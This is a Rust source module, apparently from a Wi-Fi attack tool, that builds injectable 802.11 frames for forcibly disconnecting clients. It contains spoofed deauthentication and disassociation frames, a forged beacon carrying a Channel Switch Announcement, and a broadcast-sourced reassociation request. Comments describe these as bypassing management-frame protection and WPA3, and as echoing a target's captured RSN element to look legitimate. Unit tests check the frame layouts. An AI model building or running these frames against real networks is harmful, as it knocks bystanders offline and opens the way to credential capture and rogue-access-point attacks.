//! 802.11 frame construction. All byte layouts follow the IEEE 802.11 standard:
//! the management/data headers, information elements, and RSN element.

use crate::util::{Mac, BROADCAST};

// Radiotap header for injection: present bitmap = TX_FLAGS, tx_flags = NO_ACK.
const RTH: [u8; 10] = [0x00, 0x00, 0x0a, 0x00, 0x00, 0x80, 0x00, 0x00, 0x28, 0x00];
const DUR: [u8; 2] = [0x3a, 0x01];

// Reason codes (IEEE 802.11).
pub const REASON_LEAVING: u16 = 3; // STA is leaving
pub const REASON_INACTIVITY: u16 = 4; // disassociated due to inactivity
pub const REASON_CLASS3: u16 = 7; // class-3 frame from nonassociated STA
pub const REASON_LEAVING_BSS: u16 = 8; // disassociated, STA leaving BSS

// Fixed supported-rate IEs (non-mandatory), a common client rate set.
const RATES_IE: [u8; 10] = [0x01, 0x08, 0x02, 0x04, 0x0b, 0x0c, 0x12, 0x16, 0x18, 0x24];
const EXT_RATES_IE: [u8; 6] = [0x32, 0x04, 0x30, 0x48, 0x60, 0x6c];
const RM_ENABLED_IE: [u8; 7] = [0x46, 0x05, 0x7b, 0x00, 0x02, 0x00, 0x00];
const SUP_OP_CLASSES_IE: [u8; 6] = [0x3b, 0x04, 0x51, 0x51, 0x53, 0x54];

fn seqctl(seq: u16) -> [u8; 2] {
    let v = (seq & 0x0fff) << 4;
    [v as u8, (v >> 8) as u8]
}

fn mgmt_header(fc0: u8, fc1: u8, a1: &Mac, a2: &Mac, a3: &Mac, seq: u16) -> Vec<u8> {
    let mut h = Vec::with_capacity(24);
    h.push(fc0);
    h.push(fc1);
    h.extend_from_slice(&DUR);
    h.extend_from_slice(a1);
    h.extend_from_slice(a2);
    h.extend_from_slice(a3);
    h.extend_from_slice(&seqctl(seq));
    h
}

fn radiotap(body: Vec<u8>) -> Vec<u8> {
    let mut f = Vec::with_capacity(RTH.len() + body.len());
    f.extend_from_slice(&RTH);
    f.extend(body);
    f
}

fn push_ssid(b: &mut Vec<u8>, ssid: &str) {
    let bytes = ssid.as_bytes();
    b.push(0);
    b.push(bytes.len() as u8);
    b.extend_from_slice(bytes);
}

/// RSN IE advertising PSK + CCMP, MFP-capable. Used when we have no captured
/// RSN to echo back (the anonymous reassociation frame).
fn rsn_psk_ccmp() -> [u8; 22] {
    [
        0x30, 0x14, // id 48, len 20
        0x01, 0x00, // version 1
        0x00, 0x0f, 0xac, 0x04, // group cipher CCMP
        0x01, 0x00, 0x00, 0x0f, 0xac, 0x04, // 1 pairwise CCMP
        0x01, 0x00, 0x00, 0x0f, 0xac, 0x02, // 1 AKM PSK
        0x80, 0x00, // RSN caps: MFP-capable
    ]
}

// --- Deauthentication / Disassociation -------------------------------------

pub fn deauth_from_ap(ap: &Mac, client: &Mac, seq: u16, reason: u16) -> Vec<u8> {
    let mut b = mgmt_header(0xc0, 0x00, client, ap, ap, seq);
    b.extend_from_slice(&reason.to_le_bytes());
    radiotap(b)
}

pub fn deauth_from_client(ap: &Mac, client: &Mac, seq: u16, reason: u16) -> Vec<u8> {
    let mut b = mgmt_header(0xc0, 0x01, ap, client, ap, seq);
    b.extend_from_slice(&reason.to_le_bytes());
    radiotap(b)
}

pub fn disassoc_from_ap(ap: &Mac, client: &Mac, seq: u16, reason: u16) -> Vec<u8> {
    let mut b = mgmt_header(0xa0, 0x00, client, ap, ap, seq);
    b.extend_from_slice(&reason.to_le_bytes());
    radiotap(b)
}

pub fn disassoc_from_client(ap: &Mac, client: &Mac, seq: u16, reason: u16) -> Vec<u8> {
    let mut b = mgmt_header(0xa0, 0x01, ap, client, ap, seq);
    b.extend_from_slice(&reason.to_le_bytes());
    radiotap(b)
}

// --- Channel Switch Announcement (PMF-resistant) ---------------------------

/// Spoofed beacon from the AP carrying a CSA element that counts clients down
/// onto a dead channel. Beacons are never protected by 802.11w, so this works
/// against PMF and WPA3. `rsn_ie` is the target's real RSN IE (id..data) when
/// captured, so the beacon looks legitimate to associated clients.
#[allow(clippy::too_many_arguments)]
pub fn csa_beacon(
    bssid: &Mac,
    ssid: &str,
    cur_channel: u8,
    rsn_ie: &[u8],
    new_channel: u8,
    count: u8,
    seq: u16,
    mode: u8,
) -> Vec<u8> {
    let mut b = mgmt_header(0x80, 0x00, &BROADCAST, bssid, bssid, seq);
    b.extend_from_slice(&[0u8; 8]); // timestamp
    b.extend_from_slice(&100u16.to_le_bytes()); // beacon interval
    b.extend_from_slice(&0x0431u16.to_le_bytes()); // capability info
    push_ssid(&mut b, ssid);
    b.extend_from_slice(&RATES_IE);
    b.extend_from_slice(&[0x03, 0x01, cur_channel]); // DS parameter set
    if rsn_ie.is_empty() {
        b.extend_from_slice(&rsn_psk_ccmp());
    } else {
        b.extend_from_slice(rsn_ie);
    }
    b.extend_from_slice(&[37, 3, mode, new_channel, count]); // CSA element
    radiotap(b)
}

/// Channel Switch Announcement action frame (spectrum management). Unlike the
/// CSA beacon this can be aimed at a single client (`dst`), so it honors a
/// whitelist; pass BROADCAST to herd every client at once.
pub fn csa_action(dst: &Mac, bssid: &Mac, new_channel: u8, count: u8, mode: u8) -> Vec<u8> {
    let mut b = mgmt_header(0xd0, 0x00, dst, bssid, bssid, 0);
    b.push(0x00); // category: spectrum management
    b.push(0x04); // action: channel switch announcement
    b.extend_from_slice(&[37, 3, mode, new_channel, count]);
    radiotap(b)
}

// --- Anonymous reassociation (PMF-resistant) -------------------------------

/// Reassociation request to the AP with a broadcast source. Many APs answer by
/// deauthenticating the broadcast address, kicking every client themselves,
/// which sidesteps management-frame protection.
pub fn anon_reassociation(ap: &Mac, ssid: &str, seq: u16) -> Vec<u8> {
    let mut b = mgmt_header(0x20, 0x00, ap, &BROADCAST, ap, seq);
    b.extend_from_slice(&0x0431u16.to_le_bytes()); // capability info
    b.extend_from_slice(&0x0014u16.to_le_bytes()); // listen interval
    b.extend_from_slice(ap); // current AP address
    push_ssid(&mut b, ssid);
    b.extend_from_slice(&RATES_IE);
    b.extend_from_slice(&EXT_RATES_IE);
    b.extend_from_slice(&rsn_psk_ccmp());
    b.extend_from_slice(&RM_ENABLED_IE);
    b.extend_from_slice(&SUP_OP_CLASSES_IE);
    radiotap(b)
}

#[cfg(test)]
mod tests {
    use super::*;

    const AP: Mac = [0x00, 0x11, 0x22, 0x33, 0x44, 0x55];
    const CLIENT: Mac = [0xaa, 0xbb, 0xcc, 0xdd, 0xee, 0xff];

    #[test]
    fn deauth_from_ap_layout() {
        let f = deauth_from_ap(&AP, &CLIENT, 1, REASON_CLASS3);
        // radiotap(10) + fc(2) + dur(2) + a1(6) + a2(6) + a3(6) + seq(2) + reason(2)
        assert_eq!(f.len(), 36);
        assert_eq!(&f[..10], &RTH);
        assert_eq!(f[10], 0xc0); // deauth subtype, mgmt
        assert_eq!(f[11], 0x00); // flags: from AP
        assert_eq!(&f[14..20], &CLIENT); // addr1 = receiver
        assert_eq!(&f[20..26], &AP); // addr2 = transmitter
        assert_eq!(&f[26..32], &AP); // addr3 = bssid
        assert_eq!(&f[32..34], &[0x10, 0x00]); // seq 1 -> (1<<4)
        assert_eq!(&f[34..36], &REASON_CLASS3.to_le_bytes());
    }

    #[test]
    fn deauth_from_client_sets_to_ds() {
        let f = deauth_from_client(&AP, &CLIENT, 0, REASON_LEAVING);
        assert_eq!(f[11], 0x01); // to_ds
        assert_eq!(&f[14..20], &AP);
        assert_eq!(&f[20..26], &CLIENT);
    }

    #[test]
    fn csa_beacon_carries_switch_element() {
        let f = csa_beacon(&AP, "netgear-2g", 6, &[], 14, 3, 7, 1);
        assert_eq!(f[10], 0x80); // beacon
        assert_eq!(&f[20..26], &AP); // addr2 = bssid
                                     // CSA element is appended last: id 37, len 3, [mode, new_chan, count]
        assert_eq!(&f[f.len() - 5..], &[37, 3, 1, 14, 3]);
    }

    #[test]
    fn anon_reassoc_is_broadcast_sourced() {
        let f = anon_reassociation(&AP, "netgear-2g", 2);
        assert_eq!(f[10], 0x20); // reassociation request
        assert_eq!(&f[14..20], &AP); // addr1 = AP
        assert_eq!(&f[20..26], &BROADCAST); // addr2 = broadcast source
        assert_eq!(&f[38..44], &AP); // current AP address
                                     // RSN IE (0x30) must be present in the body
        assert!(f.windows(2).any(|w| w == [0x30, 0x14]));
    }
}
